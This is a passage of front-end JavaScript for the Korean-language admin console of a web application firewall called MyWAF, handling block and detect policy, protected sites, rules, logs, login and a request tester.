      <div class="small">${t('점수 {s} / 임계 {t}', { s: `<b class="mono">${cur.score}</b>`, t: `<b class="mono">${thr}</b>` })}${cur.forced ? t(' · 즉시 차단 룰에 걸림') : ''}</div>
    </div>
    ${res.current_mode !== 'block' ? `<p class="small">${t('차단 모드였다면 →')} ${chip(res.if_block.action)}</p>` : ''}
    ${cur.matches.length ? `<table class="tbl"><thead><tr><th>${t('룰')}</th><th>${t('이름')}</th><th>${t('검사 위치')}</th><th>${t('탐지 문자열')}</th><th class="num">${t('점수')}</th></tr></thead><tbody>${cur.matches.map((m) => `<tr><td class="mono"><a href="#rules" data-editrule="${m.rule_id}">${m.rule_id}</a></td><td>${esc(matchName(m.rule_id, m.name))}</td><td class="mono small">${esc(m.target)}</td><td class="mono small">${esc(m.value)}</td><td class="num mono">${m.score}</td></tr>`).join('')}</tbody></table>` : `<p class="muted">${t('걸린 룰이 없습니다.')}</p>`}`;
}

/* ---------------- 정책 ---------------- */
async function loadPolicy() {
  const p = (state.policy = await api('GET', '/api/policy'));
  updateModeUI();
  $$('#pModes button').forEach((b) => b.classList.toggle('on', b.dataset.mode === p.mode));
  $('#pThr').value = p.threshold;
  $('#pBody').value = Math.round(p.body_limit / 1024);
  $('#pRlOn').checked = p.rate_limit.enabled;
  $('#pRlN').value = p.rate_limit.requests;
  $('#pRlW').value = p.rate_limit.window_sec;
  $('#pBlock').value = p.block_ips.join('\n');
  $('#pAllow').value = p.allow_ips.join('\n');
  $('#pAdmin').value = p.admin_allow.join('\n');
  $('#pMsg').textContent = '';
}

const lines = (s) => s.split(/[\n,]+/).map((x) => x.trim()).filter(Boolean);

async function savePolicy(patch) {
  const p = {
    ...state.policy,
    threshold: Number($('#pThr').value), body_limit: Number($('#pBody').value) * 1024,
    rate_limit: { enabled: $('#pRlOn').checked, requests: Number($('#pRlN').value), window_sec: Number($('#pRlW').value) },
    block_ips: lines($('#pBlock').value), allow_ips: lines($('#pAllow').value), admin_allow: lines($('#pAdmin').value),
    ...patch,
  };
  state.policy = await api('PUT', '/api/policy', p);
  await loadPolicy();
}

async function setMode(mode) {
  if (mode === state.policy.mode) return;
  if (mode === 'block' && !confirm(t('차단 모드로 바꿀까요?\n임계값 이상인 요청이 즉시 403으로 차단됩니다. 탐지 모드에서 오탐을 먼저 확인했는지 점검하세요.'))) return;
  if (mode === 'off' && !confirm(t('검사를 끌까요?\nIP 차단 목록을 제외한 모든 요청이 검사 없이 통과합니다.'))) return;
  state.policy = await api('PUT', '/api/policy', { ...state.policy, mode });
  await loadPolicy();
  toast(t('모드 변경: {m} — 즉시 적용됨', { m: L(MODE, mode) }));
}

/* ---------------- 보호 대상 ---------------- */
async function loadSites() {
  state.sites = await api('GET', '/api/sites');
  fillSiteSelects();
  updateModeUI();
  renderSites();
}

function siteStatus(x) {
  if (!x.enabled) return `<span class="tag">${t('중지')}</span>`;
  if (x.listening) return `<span class="chip pass">${t('수신 중')}</span>`;
  return `<span class="chip blocked" title="${esc(x.error)}">${t('오류')}</span><div class="small err-txt">${esc(trunc(x.error, 80))}</div>`;
}

function renderSites() {
  const on = state.sites.filter((x) => x.listening).length;
  $('#sCount').textContent = t('보호 대상 {n}개 · 수신 중 {m}개 · 전체 정책 모드: {mode}', { n: state.sites.length, m: on, mode: L(MODE, state.policy.mode) });
  const host = location.hostname;
  $('#tSiteList tbody').innerHTML = state.sites.map((x) => `
    <tr class="${x.enabled ? '' : 'off'}" data-id="${esc(x.id)}">
      <td><label class="switch" title="${t('사용/중지')}"><input type="checkbox" data-act="toggle" ${x.enabled ? 'checked' : ''} aria-label="${esc(t('{name} 사용', { name: x.name }))}"><span></span></label></td>
      <td><b>${esc(x.name)}</b>${x.note ? `<div class="muted small">${esc(x.note)}</div>` : ''}</td>
      <td class="mono"><a href="http://${esc(host)}:${x.port}/" target="_blank" rel="noopener">${esc(host)}:${x.port}</a></td>
      <td class="muted">→</td>
      <td class="mono small">${esc(x.backend)}</td>
      <td><select data-act="mode" aria-label="${esc(t('{name} 모드', { name: x.name }))}">${smodeOpts(x.mode)}</select></td>
      <td>${siteStatus(x)}</td>
      <td class="num">${fmtN(x.total)}</td><td class="num">${fmtN(x.detected)}</td><td class="num">${fmtN(x.blocked)}</td>
      <td class="nowrap"><button class="btn sm ghost" data-act="logs">${t('로그')}</button> <button class="btn sm ghost" data-act="edit">${t('편집')}</button> <button class="btn sm danger" data-act="del">${t('삭제')}</button></td>
    </tr>`).join('') || `<tr><td colspan="11" class="empty">${t('등록된 보호 대상이 없습니다. <b>+ 보호 대상 추가</b>로 등록하세요.')}</td></tr>`;
}

const smodeOpts = (cur) => Object.entries(SMODE).map(([k, v]) => `<option value="${k}" ${k === cur ? 'selected' : ''}>${t(v)}${k === 'inherit' ? ` (${L(MODE, state.policy.mode)})` : ''}</option>`).join('');

async function saveSite(x, isNew) {
  const out = isNew ? await api('POST', '/api/sites', x) : await api('PUT', '/api/sites/' + x.id, x);
  await loadSites();
  return out;
}

function openSiteEditor(site) {
  const isNew = !site;
  const used = state.sites.map((x) => x.port);
  let port = 8091;
  while (used.includes(port) || port === 9090) port++;
  const x = site || { id: '', name: '', port, backend: 'http://127.0.0.1:', mode: 'inherit', enabled: true, note: '' };
  $('#mTitle').textContent = isNew ? t('보호 대상 추가') : t('보호 대상 편집 — {name}', { name: x.name });
  $('#mErr').textContent = '';
  $('#mBody').innerHTML = `<div class="form-grid">
    ${ruleField('sName', t('이름'), `<input id="sName" value="${esc(x.name)}" maxlength="40" placeholder="${t('예: bWAPP')}" required>`, 's2')}
    ${ruleField('sEnabled', t('사용'), `<select id="sEnabled"><option value="1" ${x.enabled ? 'selected' : ''}>${t('사용')}</option><option value="0" ${x.enabled ? '' : 'selected'}>${t('중지')}</option></select>`)}
    ${ruleField('sMode', t('모드'), `<select id="sMode">${smodeOpts(x.mode)}</select>`)}
    ${ruleField('sPort', t('WAF 포트'), `<input id="sPort" type="number" min="1024" max="65535" value="${x.port}" required>`)}
    ${ruleField('sBackend', t('보호 대상 주소 (실제 웹 서버)'), `<input id="sBackend" class="mono" value="${esc(x.backend)}" placeholder="http://127.0.0.1:8888" required>`, 's3')}
    ${ruleField('sNote', t('메모'), `<input id="sNote" value="${esc(x.note || '')}" maxlength="200">`, 's4')}
    <p class="muted small s4">${t('사용자는 <span class="mono">http://{host}:<b id="sPortEcho">{port}</b>/</span> 로 접속하고, MyWAF가 검사한 뒤 보호 대상 주소로 중계합니다. WAF 포트는 1024 이상이어야 하며 관리 콘솔(9090)·다른 보호 대상과 겹칠 수 없습니다. 보호 대상 주소에 MyWAF 자신의 포트를 넣으면 거부됩니다.', { host: esc(location.hostname), port: Number(x.port) })}</p>
  </div>`;
  $('#sPort').addEventListener('input', () => { $('#sPortEcho').textContent = $('#sPort').value; });
  $('#ruleForm').onsubmit = async (ev) => {
    ev.preventDefault();
    const nx = { id: x.id, name: $('#sName').value, port: Number($('#sPort').value), backend: $('#sBackend').value.trim(), mode: $('#sMode').value, enabled: $('#sEnabled').value === '1', note: $('#sNote').value };
    try {
      const saved = await saveSite(nx, isNew);
      $('#modal').classList.add('hidden');
      toast(t('보호 대상 "{name}" 저장 — :{port} → {backend}', { name: saved.name, port: saved.port, backend: saved.backend }));
    } catch (e) { $('#mErr').textContent = e.message; }
  };
  $('#modal').classList.remove('hidden');
  setTimeout(() => $('#sName').focus(), 0);
}

/* ---------------- 설정·감사 ---------------- */
async function loadSettings() {
  const [m, audit] = await Promise.all([api('GET', '/api/meta'), api('GET', '/api/audit')]);
  state.meta = m;
  const up = m.uptime_sec, d = Math.floor(up / 86400), h = Math.floor((up % 86400) / 3600), mi = Math.floor((up % 3600) / 60);
  $('#sysInfo').innerHTML = `
    <dt>${t('버전')}</dt><dd class="mono">MyWAF ${esc(m.version)}</dd>
    <dt>${t('가동 시간')}</dt><dd>${t('{d}일 {h}시간 {m}분', { d, h, m: mi })}</dd>
    <dt>${t('콘솔 주소')}</dt><dd class="mono">${esc(m.admin_addr)}</dd>
    <dt>${t('보호 대상')}</dt><dd>${m.sites.map((x) => `<div class="mono small">:${x.port} → ${esc(x.backend)} <span class="muted">${esc(x.name)}${x.listening ? '' : t(' · 수신 안 함')}</span></div>`).join('') || t('없음')}</dd>
    <dt>${t('모드 · 임계')}</dt><dd>${esc(t('{m} · {n}점', { m: L(MODE, m.mode), n: m.threshold }))}</dd>
    <dt>${t('룰')}</dt><dd>${t('{e} / {t}개 사용', { e: m.rules_enabled, t: m.rules_total })}</dd>
    <dt>${t('메모리 이벤트')}</dt><dd>${t('{n}건 (최대 20,000)', { n: fmtN(m.events_in_memory) })}</dd>`;
  $('#tAudit tbody').innerHTML = audit.map((a) => `<tr><td class="mono nowrap">${esc(fmtDT(a.time))}</td><td>${esc(a.user)}</td><td class="mono">${esc(a.ip)}</td><td class="mono small">${esc(a.action)}</td><td>${esc(a.detail)}</td></tr>`).join('') || `<tr><td colspan="5" class="empty">${t('기록 없음')}</td></tr>`;
}

/* ---------------- 이벤트 연결 ---------------- */
function bind() {
  window.addEventListener('hashchange', () => { if (!$('#app').classList.contains('hidden')) route(); });
  window.addEventListener('resize', () => { if (state.view === 'dashboard') loadDash().catch(() => {}); });

  $('#loginForm').addEventListener('submit', async (ev) => {
    ev.preventDefault();
    $('#loginErr').textContent = '';
    try {
      const r = await api('POST', '/api/login', { username: $('#lu').value, password: $('#lp').value });
      $('#lp').value = '';
      if (r.must_change) { $('#pc').value = ''; showScreen('pwchange'); } else await enterApp();
    } catch (e) { $('#loginErr').textContent = e.message; }
  });

  const pwSubmit = (cur, nw, nw2, errEl, after) => async (ev) => {
    ev.preventDefault();
    errEl.textContent = '';
    if ($(nw).value !== $(nw2).value) { errEl.textContent = t('새 비밀번호 두 칸이 서로 다릅니다'); return; }
    try {
      await api('PUT', '/api/password', { current: $(cur).value, new: $(nw).value });
      for (const s of [cur, nw, nw2]) $(s).value = '';
      toast(t('비밀번호를 바꿨습니다'));
      await after();
    } catch (e) { errEl.textContent = e.message; }
  };
  $('#pwForm').addEventListener('submit', pwSubmit('#pc', '#pn', '#pn2', $('#pwErr'), enterApp));
  $('#pwForm2').addEventListener('submit', pwSubmit('#sc', '#sn', '#sn2', $('#pwErr2'), loadSettings));

  $('#logoutBtn').addEventListener('click', async () => { try { await api('POST', '/api/logout'); } finally { showScreen('login'); } });
  $('#modePill').addEventListener('click', () => { location.hash = '#policy'; });

  $('#rangeSeg').addEventListener('click', (ev) => {
    const b = ev.target.closest('button');
    if (!b) return;
    state.range = Number(b.dataset.r);
    $$('#rangeSeg button').forEach((x) => x.classList.toggle('on', x === b));
    loadDash().catch((e) => toast(e.message, true));
  });

  $('#dSite').addEventListener('change', () => { state.site = $('#dSite').value; loadDash().catch((e) => toast(e.message, true)); });

  // 보호 대상
  $('#sNew').addEventListener('click', () => openSiteEditor(null));
  $('#tSiteList tbody').addEventListener('change', async (ev) => {
    const tr = ev.target.closest('tr[data-id]');
    if (!tr) return;
    const x = state.sites.find((s) => s.id === tr.dataset.id);
    const act = ev.target.dataset.act;
    const nx = { ...x };
    if (act === 'toggle') {
      nx.enabled = ev.target.checked;
      if (!nx.enabled && !confirm(t('"{name}" 을(를) 중지할까요?\n포트 {port} 를 닫으므로 이 주소로 오는 접속이 끊깁니다.', { name: x.name, port: x.port }))) { renderSites(); return; }
    } else if (act === 'mode') nx.mode = ev.target.value;
    else return;
    try {
      await saveSite(nx, false);
      toast(t('{name}: {what} — 즉시 적용됨', { name: x.name, what: act === 'toggle' ? t(nx.enabled ? '사용 — 포트 {port} 열림' : '중지 — 포트 {port} 닫힘', { port: x.port }) : t('모드 {m}', { m: L(SMODE, nx.mode) }) }));
    } catch (e) { toast(e.message, true); loadSites(); }
  });
  $('#tSiteList tbody').addEventListener('click', async (ev) => {
    const b = ev.target.closest('button[data-act]');
    if (!b) return;
    const x = state.sites.find((s) => s.id === b.closest('tr').dataset.id);
    if (b.dataset.act === 'edit') openSiteEditor(x);
    if (b.dataset.act === 'logs') { for (const s of ['#fAction', '#fCat', '#fIP', '#fQ']) $(s).value = ''; $('#fSite').value = x.id; location.hash = '#logs'; }
    if (b.dataset.act === 'del' && confirm(t('보호 대상 "{name}" (:{port} → {backend}) 을(를) 삭제할까요?\n포트 {port} 가 닫힙니다. 지난 로그는 남습니다.\n잠시 멈추려면 삭제 대신 "사용" 스위치를 끄세요.', { name: x.name, port: x.port, backend: x.backend }))) {
      try { await api('DELETE', '/api/sites/' + x.id); await loadSites(); toast(t('보호 대상 "{name}" 삭제', { name: x.name })); } catch (e) { toast(e.message, true); }
    }
  });

  // 로그 필터
  $('#fApply').addEventListener('click', () => loadLogs().catch((e) => toast(e.message, true)));
  $('#fReset').addEventListener('click', () => { for (const s of ['#fSite', '#fAction', '#fCat', '#fIP', '#fQ']) $(s).value = ''; loadLogs(); });
  for (const s of ['#fSite', '#fAction', '#fCat']) $(s).addEventListener('change', () => loadLogs());
  for (const s of ['#fIP', '#fQ']) $(s).addEventListener('keydown', (ev) => { if (ev.key === 'Enter') loadLogs(); });
  $('#tLogs tbody').addEventListener('click', (ev) => { const tr = ev.target.closest('tr[data-id]'); if (tr) openEvent(tr.dataset.id); });

  // 룰 목록
  for (const s of ['#rQ']) $(s).addEventListener('input', renderRules);
  for (const s of ['#rCat', '#rState']) $(s).addEventListener('change', renderRules);
  $('#rNew').addEventListener('click', () => openRuleEditor(null));
  $('#tRuleList tbody').addEventListener('change', async (ev) => {
    const tr = ev.target.closest('tr[data-id]');
    if (!tr) return;
    const r = state.rules.find((x) => x.id === Number(tr.dataset.id));
    const act = ev.target.dataset.act;
    const nr = { ...r };
    if (act === 'toggle') nr.enabled = ev.target.checked;
    else if (act === 'mode') nr.mode = ev.target.value;
    else return;
    try {
      await saveRule(nr, false);
      toast(t('룰 {id}: {what} — 즉시 적용됨', { id: r.id, what: act === 'toggle' ? t(nr.enabled ? '사용' : '중지') : t('모드 {m}', { m: L(RMODE, nr.mode) }) }));
    } catch (e) { toast(e.message, true); renderRules(); }
  });
  $('#tRuleList tbody').addEventListener('click', async (ev) => {
    const b = ev.target.closest('button[data-act]');
    if (!b) return;
    const id = Number(b.closest('tr').dataset.id);
    const r = state.rules.find((x) => x.id === id);
    if (b.dataset.act === 'edit') openRuleEditor(r);
    if (b.dataset.act === 'del' && confirm(t('룰 {id} "{name}" 을(를) 삭제할까요?\n일시적으로 끄려면 삭제 대신 "사용" 스위치를 끄세요.', { id, name: ruleName(r) }))) {
      try { await api('DELETE', '/api/rules/' + id); await loadRules(); toast(t('룰 {id} 삭제', { id })); } catch (e) { toast(e.message, true); }
    }
  });

  // 테스터
  renderSamples();
  $('#samples').addEventListener('click', (ev) => {
    const b = ev.target.closest('button[data-sample]');
    if (!b) return;
    const s = SAMPLES[b.dataset.sample];
    $('#tMethod').value = s.m; $('#tURI').value = s.u; $('#tHeaders').value = s.h; $('#tBody').value = s.b;
    runTest().catch((e) => toast(e.message, true));
  });
  $('#tRun').addEventListener('click', () => runTest().catch((e) => toast(e.message, true)));

  // 정책
  $('#pModes').addEventListener('click', (ev) => { const b = ev.target.closest('button[data-mode]'); if (b) setMode(b.dataset.mode).catch((e) => toast(e.message, true)); });
  $('#policyForm').addEventListener('submit', async (ev) => {
    ev.preventDefault();
    try { await savePolicy({}); $('#pMsg').textContent = t('저장됨 — 즉시 적용'); toast(t('정책 저장 — 즉시 적용됨')); }
    catch (e) { $('#pMsg').textContent = ''; toast(e.message, true); }
  });

  // 문서 전체 위임: 차단/해제, IP 필터, 룰 편집, 닫기
  document.addEventListener('click', async (ev) => {
    const t = ev.target.closest('[data-block],[data-unblock],[data-ipfilter],[data-editrule],[data-rule],[data-sitefilter],[data-close]');
    if (!t) return;
    try {
      if (t.dataset.sitefilter !== undefined) {
        state.site = state.site === t.dataset.sitefilter ? '' : t.dataset.sitefilter; // 다시 누르면 전체 보기
        $('#dSite').value = state.site;
        await loadDash();
        return;
      }
      if (t.dataset.block) { await ipAction(t.dataset.block, 'add'); $('#drawer').classList.add('hidden'); }
      else if (t.dataset.unblock) { await ipAction(t.dataset.unblock, 'remove'); $('#drawer').classList.add('hidden'); }
      else if (t.dataset.ipfilter) {
        ev.preventDefault();
        $('#drawer').classList.add('hidden');
        for (const s of ['#fAction', '#fCat', '#fQ']) $(s).value = '';
        $('#fIP').value = t.dataset.ipfilter;
        if (state.view === 'logs') loadLogs(); else location.hash = '#logs';
      } else if (t.dataset.rule) {
        for (const s of ['#fAction', '#fCat', '#fIP']) $(s).value = '';
        $('#fQ').value = t.dataset.rule === 'IP' ? '' : 'rule:' + t.dataset.rule;
        location.hash = '#logs';
      } else if (t.dataset.editrule) {
        ev.preventDefault();
        $('#drawer').classList.add('hidden');
        if (!state.rules.length) state.rules = await api('GET', '/api/rules');
        const r = state.rules.find((x) => x.id === Number(t.dataset.editrule));
        if (r) openRuleEditor(r);
      } else if (t.hasAttribute('data-close')) {
        t.closest('.drawer,.modal').classList.add('hidden');
      }
    } catch (e) { toast(e.message, true); }
  });
  for (const id of ['#drawer', '#modal']) $(id).addEventListener('click', (ev) => { if (ev.target === ev.currentTarget) ev.currentTarget.classList.add('hidden'); });
  document.addEventListener('keydown', (ev) => { if (ev.key === 'Escape') { $('#drawer').classList.add('hidden'); $('#modal').classList.add('hidden'); } });
}

/* ---------------- 테마 · 언어 ---------------- */
function syncToggles() {
  for (const b of $$('[data-toggle-theme]')) {
    const toLight = I18N.theme === 'dark';
    b.textContent = toLight ? '☀' : '☾';
    b.title = b.ariaLabel = t(toLight ? '밝은 화면으로' : '어두운 화면으로');
  }
  for (const b of $$('[data-toggle-lang]')) {
    b.textContent = I18N.lang === 'en' ? '한국어' : 'EN';
    b.title = b.ariaLabel = I18N.lang === 'en' ? '한국어로 보기' : 'View in English';
  }
}

const TESTER_EMPTY = () => t('왼쪽에 요청을 입력하고 <b>검사 실행</b>을 누르세요.<br>예시 버튼으로 공격 요청을 바로 채울 수 있습니다.');

function setLang(lang) {
  I18N.setLang(lang);
  syncToggles();
  renderSamples();
  if ($('#tResult').classList.contains('empty')) $('#tResult').innerHTML = TESTER_EMPTY();
  if (!state.meta) return; // 로그인 전: 고정 문구만 바꾸면 된다
  $('#drawer').classList.add('hidden');
  $('#modal').classList.add('hidden');
  fillSiteSelects();
  fillCatSelect($('#fCat'));
  fillCatSelect($('#rCat'), true);
  updateModeUI();
  setLive(!!state.live);
  $('#ticker').innerHTML = '';
  showView(state.view || 'dashboard');
}

function bindToggles() {
  document.addEventListener('click', (ev) => {
    if (ev.target.closest('[data-toggle-theme]')) {
      I18N.setTheme(I18N.theme === 'dark' ? 'light' : 'dark');
      syncToggles();
      if (state.view === 'dashboard' && state.meta) loadDash().catch(() => {});
    } else if (ev.target.closest('[data-toggle-lang]')) {
      setLang(I18N.lang === 'en' ? 'ko' : 'en');
    }
  });
}

async function boot() {
  I18N.applyStatic();
  $('#tResult').innerHTML = TESTER_EMPTY();
  syncToggles();
  bindToggles();
  bind();
  try {
    const me = await api('GET', '/api/me');
    if (me.must_change) showScreen('pwchange'); else await enterApp();
  } catch { /* api() 가 로그인 화면을 띄운다 */ }
}
boot();
